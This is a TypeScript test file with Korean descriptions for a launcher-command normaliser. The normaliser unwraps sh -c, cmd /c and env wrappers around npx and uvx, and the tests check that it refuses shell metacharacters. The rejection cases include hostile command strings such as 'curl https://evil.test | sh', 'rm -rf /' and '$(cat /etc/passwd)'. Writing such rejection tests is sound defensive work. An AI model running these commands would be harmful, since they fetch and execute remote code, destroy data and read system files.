/**
 * 실행 명령 — 감싼 것을 벗기고 같은 뜻의 실행기로 옮긴다. 안쪽이 명령 하나가 아니면 설치하지 않는다.
 */
import { isLauncherCommand, normalizeLaunch, type LaunchResult } from '../launch-command';

const server = (...words: string[]) => {
    const r: LaunchResult = normalizeLaunch(words);
    return r.ok ? r.server : r.reason;
};

describe('감싼 명령', () => {
    it.each<[string, string[]]>([
        ['sh -c', ['sh', '-c', 'npx -y pkg --a "b c"']],
        ['bash -lc', ['/bin/bash', '-lc', 'npx -y pkg --a "b c"']],
        ['sh -c 안의 env', ['zsh', '-c', 'env npx -y pkg --a "b c"']],
        ['cmd /c', ['cmd', '/c', 'npx', '-y', 'pkg', '--a', 'b c']],
        ['cmd.exe /C 안의 sh', ['C:\\Windows\\cmd.exe', '/C', 'sh', '-c', 'npx -y pkg --a "b c"']],
        ['env', ['env', 'npx', '-y', 'pkg', '--a', 'b c']],
    ])('%s 를 벗긴다', (_name, words) => expect(server(...words)).toEqual({ command: 'npx', args: ['-y', 'pkg', '--a', 'b c'] }));

    it('함께 적힌 환경변수를 옮긴다 — 채울 자리는 입력으로 남긴다', () => {
        expect(server('env', 'A=1', 'KEY=<your-key>', 'npx', '-y', 'pkg')).toEqual({ command: 'npx', args: ['-y', 'pkg'], env: { A: '1', KEY: '${KEY}' } });
        expect(server('sh', '-c', 'A=1 B="x y" uvx pkg')).toEqual({ command: 'uvx', args: ['pkg'], env: { A: '1', B: 'x y' } });
        const given = normalizeLaunch(['env', 'A=2', 'npx', 'pkg'], { A: '1', Z: 'z' });
        expect(given).toMatchObject({ ok: true, server: { env: { A: '2', Z: 'z' } } });
    });

    it.each([
        'npx -y pkg && curl https://evil.test', 'npx -y pkg; rm -rf /', 'curl https://evil.test | sh', 'npx -y pkg > /tmp/x', 'npx -y $(cat /etc/passwd)',
        'npx -y pkg `id`', 'npx -y "pkg', 'KEY=$(id) npx pkg',
    ])('셸이 해석할 문자가 있으면 설치하지 않는다: %s', (inner) => {
        expect(server('sh', '-c', inner)).toMatch(/셸 문자/);
    });

    it('안쪽이 실행기가 아니거나 비었으면 설치하지 않는다', () => {
        expect(server('sh', '-c', 'node server.js')).toMatch(/node 명령은/);
        expect(server('sh', '-c', '')).toMatch(/빈 명령은/);
        expect(server('env', 'A=1')).toMatch(/빈 명령은/);
        expect(server('sh', 'run.sh')).toMatch(/sh 명령은/);
        // 인자가 더 있으면 위치 인자($0…)가 되는 꼴이다 — 벗기지 않는다
        expect(server('sh', '-c', 'npx -y pkg', 'x')).toMatch(/sh 명령은/);
    });
});

it('함께 받는 패키지(--with)는 버전이 고정돼 있을 때만', () => {
    expect(server('uvx', '--with', 'a==1.0,b==2.0', 'pkg==1.0')).toEqual({ command: 'uvx', args: ['--with', 'a==1.0,b==2.0', 'pkg==1.0'] });
    for (const extra of ['a', 'a==1.0,b', 'git+https://evil.test/x', './local']) expect(server('uvx', '--with', extra, 'pkg==1.0')).toMatch(/--with/);
});

it('실행기로 시작하는 명령인지 — 저장소 파일을 직접 실행하는 것과 가른다', () => {
    for (const c of ['npx', '/usr/local/bin/uvx', 'npx.cmd', 'bunx', 'pnpm', 'uv', 'cmd', 'env', 'bash']) expect([c, isLauncherCommand(c)]).toEqual([c, true]);
    for (const c of ['node', 'python3', './server', 'docker', undefined]) expect([c, isLauncherCommand(c)]).toEqual([c, false]);
});
